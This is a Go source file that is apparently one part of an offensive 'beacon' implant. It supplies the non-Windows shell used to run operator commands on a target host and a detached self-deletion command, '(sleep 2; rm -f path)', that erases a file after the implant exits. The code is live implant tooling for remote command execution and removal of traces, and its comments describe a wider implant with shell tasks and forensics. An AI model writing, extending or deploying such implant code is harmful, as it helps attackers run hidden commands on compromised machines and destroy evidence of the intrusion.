//go:build !windows

package beacon

import (
	"context"
	"fmt"
	"os/exec"
	"strings"
)

// The shell of the host the implant runs on.
//
// Every place in the implant that runs a line of commands had "/bin/sh"
// written into it, which is the right answer on every host this implant was
// ever run on and no answer at all on the one host it was never run on.  The
// shell is named here, once, for the build: a Windows build gets a Windows
// shell and everything above this file -- the senses, the shell task, the
// forensics -- is the same code.
//
// A POSIX host has the shell the implant always used, and it is named by path
// so a PATH on the target cannot choose another one.

// shellCommand is the shell that runs a line, and the flag that says a line
// follows.  The context is the operator's time limit, when there is one.
func shellCommand(ctx context.Context, line string) *exec.Cmd {
	return exec.CommandContext(ctx, "/bin/sh", "-c", line)
}

// shellName is how the platform is described in a report.
const shellName = "/bin/sh"

// deletionLine is the line that removes a path after this process ends.
//
// The quoting is the POSIX one: a single quote inside a single-quoted string
// is written by closing the string, escaping a quote and opening it again.  A
// path with a quote in it is a path a shell would otherwise read as the end of
// the string and the start of a command.
func deletionLine(path string) string {
	quoted := "'" + strings.ReplaceAll(path, "'", `'\''`) + "'"
	return fmt.Sprintf("(sleep 2; rm -f %s) >/dev/null 2>&1 &", quoted)
}
